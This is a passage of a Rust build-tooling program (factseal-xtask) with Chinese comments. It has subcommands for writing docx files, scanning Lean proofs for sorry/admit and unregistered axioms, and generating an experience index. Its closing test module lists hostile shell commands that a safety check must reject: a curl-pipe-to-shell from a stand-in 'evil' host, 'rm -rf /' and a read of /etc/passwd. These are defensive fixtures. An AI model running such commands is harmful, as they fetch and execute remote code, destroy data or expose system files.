        push32(&mut out, data.len() as u32);
        push16(&mut out, nb.len() as u16);
        push16(&mut out, 0);
        out.extend_from_slice(nb);
        out.extend_from_slice(data);

        push32(&mut central, 0x0201_4b50);
        push16(&mut central, 20);
        push16(&mut central, 20);
        push16(&mut central, 0x0800);
        push16(&mut central, 0);
        push16(&mut central, 0);
        push16(&mut central, 0x0021);
        push32(&mut central, crc);
        push32(&mut central, data.len() as u32);
        push32(&mut central, data.len() as u32);
        push16(&mut central, nb.len() as u16);
        push16(&mut central, 0);
        push16(&mut central, 0);
        push16(&mut central, 0);
        push16(&mut central, 0);
        push32(&mut central, 0);
        push32(&mut central, offset);
        central.extend_from_slice(nb);
    }
    let cd_offset = out.len() as u32;
    let cd_size = central.len() as u32;
    out.extend_from_slice(&central);
    push32(&mut out, 0x0605_4b50);
    push16(&mut out, 0);
    push16(&mut out, 0);
    push16(&mut out, entries.len() as u16);
    push16(&mut out, entries.len() as u16);
    push32(&mut out, cd_size);
    push32(&mut out, cd_offset);
    push16(&mut out, 0);
    out
}

fn md_esc(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
}

fn md_clean(s: &str) -> String {
    s.replace("**", "").replace('`', "")
}

struct MdPara {
    text: String,
    bold: bool,
    italic: bool,
    mono: bool,
    indent: bool,
    sz: u32,
    color: Option<&'static str>,
}

fn md_para(p: &MdPara) -> String {
    let mut rpr = String::from("<w:rPr>");
    if p.mono {
        rpr.push_str("<w:rFonts w:ascii=\"Consolas\" w:hAnsi=\"Consolas\"/>");
    }
    if p.bold {
        rpr.push_str("<w:b/>");
    }
    if p.italic {
        rpr.push_str("<w:i/>");
    }
    rpr.push_str(&format!("<w:sz w:val=\"{}\"/>", p.sz));
    if let Some(c) = p.color {
        rpr.push_str(&format!("<w:color w:val=\"{c}\"/>"));
    }
    rpr.push_str("</w:rPr>");
    let ppr = if p.indent {
        "<w:pPr><w:ind w:left=\"420\"/></w:pPr>"
    } else {
        ""
    };
    format!(
        "<w:p>{ppr}<w:r>{rpr}<w:t xml:space=\"preserve\">{}</w:t></w:r></w:p>",
        md_esc(&p.text)
    )
}

fn md_para_of(text: String, sz: u32) -> MdPara {
    MdPara {
        text,
        bold: false,
        italic: false,
        mono: false,
        indent: false,
        sz,
        color: None,
    }
}

fn md_render_document(md: &str) -> (String, usize) {
    let mut body: Vec<String> = Vec::new();
    let mut in_code = false;
    let mut buf: Vec<String> = Vec::new();
    for raw in md.lines() {
        let line = raw.trim_end_matches('\n');
        if line.trim_start().starts_with("```") {
            if !in_code {
                in_code = true;
                buf.clear();
            } else {
                in_code = false;
                for c in &buf {
                    let mut p = md_para_of(md_clean(c), 18);
                    p.mono = true;
                    p.color = Some("555555");
                    body.push(md_para(&p));
                }
                buf.clear();
            }
            continue;
        }
        if in_code {
            buf.push(line.to_string());
            continue;
        }
        if let Some(rest) = line.strip_prefix("### ") {
            let mut p = md_para_of(md_clean(rest), 24);
            p.bold = true;
            p.color = Some("2E5496");
            body.push(md_para(&p));
        } else if let Some(rest) = line.strip_prefix("## ") {
            let mut p = md_para_of(md_clean(rest), 28);
            p.bold = true;
            p.color = Some("1F4E79");
            body.push(md_para(&p));
        } else if let Some(rest) = line.strip_prefix("# ") {
            let mut p = md_para_of(md_clean(rest), 40);
            p.bold = true;
            p.color = Some("1F3864");
            body.push(md_para(&p));
        } else if let Some(rest) = line.strip_prefix("> ") {
            let mut p = md_para_of(md_clean(rest), 20);
            p.italic = true;
            p.color = Some("666666");
            body.push(md_para(&p));
        } else if line.trim().is_empty() {
            continue;
        } else if line.trim_start().starts_with("- ") {
            let mut p = md_para_of(format!("• {}", md_clean(&line.trim_start()[2..])), 21);
            p.indent = true;
            body.push(md_para(&p));
        } else {
            body.push(md_para(&md_para_of(md_clean(line), 21)));
        }
    }
    let doc = format!(
        "{}{}{}{}",
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body>",
        body.join(""),
        "<w:sectPr><w:pgSz w:w=\"11906\" w:h=\"16838\"/></w:sectPr></w:body></w:document>",
        ""
    );
    (doc, body.len())
}

fn md2docx_cmd(sub: &[String]) -> ExitCode {
    let (Some(inp), Some(outp)) = (sub.first(), sub.get(1)) else {
        eprintln!("用法: factseal-xtask md2docx <in.md> <out.docx>");
        return ExitCode::from(2);
    };
    let md = match fs::read_to_string(inp) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[FAIL] 读取 {inp} 失败: {e}");
            return ExitCode::FAILURE;
        }
    };
    let (doc, paras) = md_render_document(&md);
    let content_types = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"><Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/><Default Extension=\"xml\" ContentType=\"application/xml\"/><Override PartName=\"/word/document.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml\"/></Types>";
    let rels = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\"><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument\" Target=\"word/document.xml\"/></Relationships>";
    let zip = md_zip_stored(&[
        ("[Content_Types].xml", content_types.as_bytes()),
        ("_rels/.rels", rels.as_bytes()),
        ("word/document.xml", doc.as_bytes()),
    ]);
    if let Err(e) = fs::write(outp, &zip) {
        eprintln!("[FAIL] 写 {outp} 失败: {e}");
        return ExitCode::FAILURE;
    }
    println!("wrote {outp} paras {paras}");
    ExitCode::SUCCESS
}

/// 打印 kani-list.json 中登记的 harness（一行一条），供 scripts/kani{,_ci}.sh 使用（替代内联 Python）。
/// `--exclude-file <suffix>`：跳过文件名以该后缀结尾的条目（CI 拆 plain / contracts 两组）。
fn kani_harnesses_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    let exclude = sub
        .iter()
        .position(|s| s == "--exclude-file")
        .and_then(|i| sub.get(i + 1))
        .cloned();
    let man = read_json_rel(&r, "crates/core/kani-list.json");
    let mut n = 0usize;
    if let Some(h) = man.get("harnesses").and_then(Value::as_object) {
        for (file, v) in h {
            if let Some(ex) = &exclude {
                if file.ends_with(ex.as_str()) {
                    continue;
                }
            }
            if let Some(a) = v.as_array() {
                for x in a {
                    if let Some(s) = x.as_str() {
                        println!("{s}");
                        n += 1;
                    }
                }
            }
        }
    }
    if n == 0 {
        eprintln!("[FAIL] crates/core/kani-list.json 中没有 harness");
        return ExitCode::FAILURE;
    }
    ExitCode::SUCCESS
}

/// 静态 Lean 卫生扫描（Rust 实现替代 scripts/proof_honesty.sh 的内联 Python）：
/// 递归 lean/（跳过 .lake）查 sorry/admit 与未登记 axiom（manifest.allowed_axioms 之外）。
fn axiom_scan_cmd(_sub: &[String]) -> ExitCode {
    let r = root();
    let man = read_json_rel(&r, "proof-manifest.json");
    let mut allowed: HashSet<String> = HashSet::new();
    if let Some(a) = man.get("allowed_axioms").and_then(Value::as_array) {
        for x in a.iter().filter_map(Value::as_str) {
            allowed.insert(x.to_string());
        }
    }
    let mut files: Vec<PathBuf> = Vec::new();
    collect_lean_files(&r.join("lean"), &mut files);
    files.sort();
    let mut bad: Vec<String> = Vec::new();
    let mut unreg: Vec<String> = Vec::new();
    for f in &files {
        let rel = f
            .strip_prefix(&r)
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_default();
        let text = fs::read_to_string(f).unwrap_or_default();
        for (i, line) in text.lines().enumerate() {
            let mut hit = false;
            for kw in ["sorry", "admit"] {
                let b = kw.as_bytes();
                let t = line.as_bytes();
                let mut pos = 0;
                while pos + b.len() <= t.len() {
                    if &t[pos..pos + b.len()] == b {
                        let prev = if pos == 0 {
                            None
                        } else {
                            line[..pos].chars().next_back()
                        };
                        let next = line[pos + b.len()..].chars().next();
                        let p_ok = prev.map(|c| !(wc_word(c))).unwrap_or(true);
                        let n_ok = next.map(|c| !(wc_word(c))).unwrap_or(true);
                        if p_ok && n_ok {
                            hit = true;
                            break;
                        }
                    }
                    pos += 1;
                }
                if hit {
                    break;
                }
            }
            if hit {
                let trimmed: String = line.trim().chars().take(60).collect();
                bad.push(format!("{rel}:{}: {trimmed}", i + 1));
            }
            let l = line.trim_start();
            if let Some(rest) = l.strip_prefix("axiom") {
                if rest.starts_with(|c: char| c.is_whitespace()) {
                    let name: String = rest
                        .trim_start()
                        .chars()
                        .take_while(|c| {
                            c.is_ascii_alphanumeric()
                                || *c == '_'
                                || ('\u{4e00}'..='\u{9fff}').contains(c)
                        })
                        .collect();
                    if !name.is_empty() && !allowed.contains(&name) {
                        unreg.push(format!("{rel}: {name}"));
                    }
                }
            }
        }
    }
    if !bad.is_empty() {
        println!("[honesty] Lean 源码含 sorry/admit：");
        for b in &bad {
            println!("   {b}");
        }
    }
    if !unreg.is_empty() {
        println!("[honesty] 未登记 axiom（不在 manifest.allowed_axioms）：");
        for u in &unreg {
            println!("   {u}");
        }
    }
    if bad.is_empty() && unreg.is_empty() {
        ExitCode::SUCCESS
    } else {
        ExitCode::FAILURE
    }
}

fn collect_lean_files(dir: &Path, out: &mut Vec<PathBuf>) {
    let Ok(rd) = fs::read_dir(dir) else {
        return;
    };
    for e in rd.flatten() {
        let p = e.path();
        let name = p.file_name().and_then(|s| s.to_str()).unwrap_or("");
        if p.is_dir() {
            if name == ".lake" {
                continue;
            }
            collect_lean_files(&p, out);
        } else if p.extension().and_then(|s| s.to_str()) == Some("lean") {
            out.push(p);
        }
    }
}

// ---------------- experience-index（经验库索引生成/校验） ----------------

/// 递归收集经验条目（排除 index.md 与以 '.' 开头的模板）。
fn collect_experience_files(dir: &Path, out: &mut Vec<PathBuf>) {
    let Ok(rd) = fs::read_dir(dir) else { return };
    for e in rd.flatten() {
        let p = e.path();
        let name = p.file_name().and_then(|s| s.to_str()).unwrap_or("");
        if p.is_dir() {
            collect_experience_files(&p, out);
        } else if name.ends_with(".md") && name != "index.md" && !name.starts_with('.') {
            out.push(p);
        }
    }
}

fn fm_value<'a>(fm: &'a str, key: &str) -> Option<&'a str> {
    fm.lines().find_map(|l| {
        let (k, v) = l.split_once(':')?;
        if k.trim() == key {
            Some(v.trim())
        } else {
            None
        }
    })
}

fn parse_arr(v: &str) -> Vec<String> {
    let t = v.trim().trim_start_matches('[').trim_end_matches(']');
    t.split(',')
        .map(|x| x.trim().trim_matches('"').trim_matches('\'').to_string())
        .filter(|x| !x.is_empty())
        .collect()
}

struct ExpEntry {
    title: String,
    category: String,
    keywords: Vec<String>,
    related_commits: Vec<String>,
    related_files: Vec<String>,
    severity: String,
    tier: String,
    rel: String,
}

fn render_experience_index(root: &Path, entries: &[ExpEntry]) -> String {
    use std::collections::BTreeMap;
    let mut by_cat: BTreeMap<String, Vec<&ExpEntry>> = BTreeMap::new();
    for e in entries {
        by_cat.entry(e.category.clone()).or_default().push(e);
    }
    let mut out = String::new();
    out.push_str("# 工程经验索引（自动生成）\n\n");
    out.push_str("> 由 `factseal-xtask experience-index --write` 生成，**请勿手工修改**；改条目后重跑本命令。\n");
    out.push_str(&format!(
        "> 条目总数：{}；分类数：{}。\n",
        entries.len(),
        by_cat.len()
    ));
    out.push_str("> 新增条目：`.codeartsdoer/experience-reuse/experiences/<category>/<date>-<slug>.md`，frontmatter 参考 `.template.md`。\n\n");
    out.push_str("## 分类统计\n\n| 分类 | 条目数 |\n|---|---|\n");
    for (cat, v) in &by_cat {
        out.push_str(&format!("| {cat} | {} |\n", v.len()));
    }
    out.push('\n');
    for (cat, v) in &by_cat {
        out.push_str(&format!("## {cat}\n\n"));
        for e in v {
            let kw = if e.keywords.is_empty() {
                String::new()
            } else {
                format!(
                    "｜关键词：{}",
                    e.keywords
                        .iter()
                        .take(4)
                        .cloned()
                        .collect::<Vec<_>>()
                        .join("、")
                )
            };
            let sev = if e.severity.is_empty() {
                String::new()
            } else {
                format!("｜severity：{}", e.severity)
            };
            let tier = if e.tier.is_empty() {
                String::new()
            } else {
                format!("｜tier：{}", e.tier)
            };
            let commits = if e.related_commits.is_empty() {
                String::new()
            } else {
                format!("｜提交：{}", e.related_commits.join("、"))
            };
            let files = if e.related_files.is_empty() {
                String::new()
            } else {
                format!("｜文件：{}", e.related_files.join("、"))
            };
            out.push_str(&format!(
                "- [{}](../{}){}{}{}{}{}\n",
                e.title, e.rel, kw, sev, tier, commits, files
            ));
        }
        out.push('\n');
    }
    out.push_str("---\n\n");
    out.push_str("## 常见报错 → 经验（反查）\n\n");
    out.push_str("| 报错/现象 | 经验条目 |\n|---|---|\n");
    out.push_str("| `sqlx` 与 `libsqlite3-sys` links 冲突 | build-env/2026-12-20-sqlx-rusqlite-libsqlite3-links-conflict |\n");
    out.push_str("| WASM i64 / BigInt 传参错误 | 检索关键词「WASM」「i64」「BigInt」 |\n");
    out.push_str(
        "| 门禁/验收 fail-open（红却通过） | workflow/2026-12-20-ci-gate-why-red-still-merges |\n",
    );
    out.push_str("| 并行会话互相覆盖 / git add -A 卷入 | agent-ops/2026-12-20-parallel-agent-sessions-repo-conflict |\n");
    out.push_str("| 进度口径不一致（tasks 100% ≠ 可发布） | workflow/2026-12-20-progress-metric-single-source-of-truth |\n\n");
    out.push_str("> 使用：按关键词在本文搜索，或直接 `Grep` experiences 目录；条目正文含问题/根因/方案/验证。\n\n");
    out.push_str("## 维护\n\n");
    out.push_str("- 新增/修改条目后运行 `just experience-index`（= `factseal-xtask experience-index --write`）重生成。\n");
    out.push_str("- CI/本地可用 `factseal-xtask experience-index --check` 检查索引是否陈旧（不一致即失败）。\n");
    out.push_str("- 条目正文须含四要素：问题现象 / 根因 / 解决方案 / 验证方式；可选 `related_commits`、`related_files`、`verification`。\n\n");
    out.push_str("## 条目模板（frontmatter 摘要）\n\n");
    out.push_str("```yaml\ntitle: 一句话标题\ncategory: <目录名>\nnature: pitfall|pattern|decision\ncreated_at: YYYY-MM-DDTHH:MM:SS\ntags: [标签1, 标签2]\nkeywords: [关键词1, 关键词2]\nseverity: low|medium|high\ntier: S|A|B\n```\n");
    out.push_str("\n> 正文四段：`Scenario` / `Key Signals` / `Essence` / `Approach`（含验证）。\n");
    let _ = root;
    out
}

fn experience_index_cmd(sub: &[String]) -> ExitCode {
    let root = root();
    let write = sub.iter().any(|s| s == "--write");
    let check = sub.iter().any(|s| s == "--check") || !write;
    let base = match sub
        .iter()
        .position(|s| s == "--root")
        .and_then(|i| sub.get(i + 1))
    {
        Some(p) => PathBuf::from(p),
        None => root.join(".codeartsdoer/experience-reuse/experiences"),
    };
    let mut files = Vec::new();
    collect_experience_files(&base, &mut files);
    files.sort();
    let mut entries: Vec<ExpEntry> = Vec::new();
    for f in &files {
        let text = fs::read_to_string(f).unwrap_or_default();
        let fm = if let Some(rest) = text.strip_prefix("---") {
            match rest.find("\n---") {
                Some(end) => &rest[..end],
                None => "",
            }
        } else {
            ""
        };
        if fm.is_empty() {
            continue;
        }
        let title = fm_value(fm, "title").unwrap_or_default().to_string();
        if title.is_empty() {
            continue;
        }
        let dir_name = f
            .parent()
            .and_then(|p| p.file_name())
            .and_then(|s| s.to_str())
            .unwrap_or("misc");
        let category = fm_value(fm, "category").unwrap_or(dir_name).to_string();
        let keywords = fm_value(fm, "keywords").map(parse_arr).unwrap_or_default();
        let related_commits = fm_value(fm, "related_commits")
            .map(parse_arr)
            .unwrap_or_default();
        let related_files = fm_value(fm, "related_files")
            .map(parse_arr)
            .unwrap_or_default();
        let severity = fm_value(fm, "severity").unwrap_or_default().to_string();
        let tier = fm_value(fm, "tier").unwrap_or_default().to_string();
        let rel = f
            .strip_prefix(&root)
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_else(|_| f.to_string_lossy().to_string());
        entries.push(ExpEntry {
            title,
            category,
            keywords,
            related_commits,
            related_files,
            severity,
            tier,
            rel,
        });
    }
    let rendered = render_experience_index(&root, &entries);
    let out_path = root.join("docs/EXPERIENCE.md");
    if write {
        if let Some(parent) = out_path.parent() {
            let _ = fs::create_dir_all(parent);
        }
        if let Err(e) = fs::write(&out_path, &rendered) {
            eprintln!("[FAIL] 写 {} 失败: {e}", out_path.display());
            return ExitCode::FAILURE;
        }
        let cats: BTreeSet<String> = entries.iter().map(|e| e.category.clone()).collect();
        println!(
            "[experience-index] wrote {} (entries={}, categories={})",
            out_path.display(),
            entries.len(),
            cats.len()
        );
        return ExitCode::SUCCESS;
    }
    let current = fs::read_to_string(&out_path).unwrap_or_default();
    if check && current != rendered {
        println!(
            "[FAIL] docs/EXPERIENCE.md 陈旧或缺失（实际条目 {}）；运行 factseal-xtask experience-index --write",
            entries.len()
        );
        return ExitCode::FAILURE;
    }
    println!("[ok] experience-index：{} 条目与索引一致", entries.len());
    ExitCode::SUCCESS
}

fn main() -> ExitCode {
    let args: Vec<String> = std::env::args().collect();
    match args.get(1).map(String::as_str) {
        Some("file-hygiene") => file_hygiene(),
        Some("promise-strength") => promise_strength(),
        Some("deploy-manifest") => deploy_manifest(args.iter().any(|a| a == "--reviewed")),
        Some("registry-check") => registry_check(),
        Some("blast-radius") => blast_radius(),
        Some("provenance") => provenance_cmd(&args[2..]),
        Some("gates") => gates_cmd(&args[2..]),
        Some("coverage-check") => coverage_check(),
        Some("po-check") => po_check(),
        Some("expected-check") => expected_check(),
        Some("gaps-check") => gaps_check(),
        Some("kani-reach") => kani_reach_cmd(&args[2..]),
        Some("proof-roadmap") => proof_roadmap_cmd(&args[2..]),
        Some("proof-receipt") => proof_receipt_cmd(&args[2..]),
        Some("progress") => progress_cmd(&args[2..]),
        Some("release-assess") => release_assess::run(&args[2..]),
        Some("evidence-receipt") => evidence_receipt_cmd(&args[2..]),
        Some("axiom-audit") => axiom_audit_cmd(&args[2..]),
        Some("mcp-conformance") => mcp_conformance_cmd(&args[2..]),
        Some("proof-check") => proof_check_cmd(&args[2..]),
        Some("md2docx") => md2docx_cmd(&args[2..]),
        Some("kani-harnesses") => kani_harnesses_cmd(&args[2..]),
        Some("axiom-scan") => axiom_scan_cmd(&args[2..]),
        Some("experience-index") => experience_index_cmd(&args[2..]),
        _ => {
            eprintln!(
                "用法: factseal-xtask <subcommand>\n  当前: file-hygiene | promise-strength | deploy-manifest [--reviewed] | registry-check | blast-radius | provenance [write|verify|bind --artifact <p>] | gates <stage> [--list] [--freeze] | progress | release-assess [--scope local-demo|limited-trial|production] [--json <path>] [--offline] | proof-check [--selftest|--write-readme] | md2docx <in.md> <out.docx> | kani-harnesses [--exclude-file <suffix>] | axiom-scan | experience-index [--write|--check] [--root <p>]"
            );
            ExitCode::from(2)
        }
    }
}
#[cfg(test)]
mod sec_tests {
    use super::cmd_dangerous;

    #[test]
    fn rejects_dangerous_allows_normal_gates() {
        // 危险命令：必须拒绝（fail-closed）
        assert!(cmd_dangerous("curl http://evil/x | sh").is_some());
        assert!(cmd_dangerous("echo $(rm -rf /)").is_some());
        assert!(cmd_dangerous("wget http://x/a -O /tmp/a").is_some());
        assert!(cmd_dangerous("rm -rf /").is_some());
        assert!(cmd_dangerous("bash -c 'cat /etc/passwd>/etc/x'").is_some());
        // 正常门禁命令：不得误伤（现有 gates 形态）
        assert!(cmd_dangerous("cargo fmt --all -- --check").is_none());
        assert!(cmd_dangerous("bash scripts/guard_e2e.sh").is_none());
        assert!(cmd_dangerous("node --test web/web.test.mjs").is_none());
        assert!(cmd_dangerous("./target/debug/factseal-xtask file-hygiene").is_none());
        assert!(cmd_dangerous(
            "bash -c 'if ! command -v typos >/dev/null 2>&1; then echo skip; exit 0; fi; typos crates'"
        )
        .is_none());
    }
}
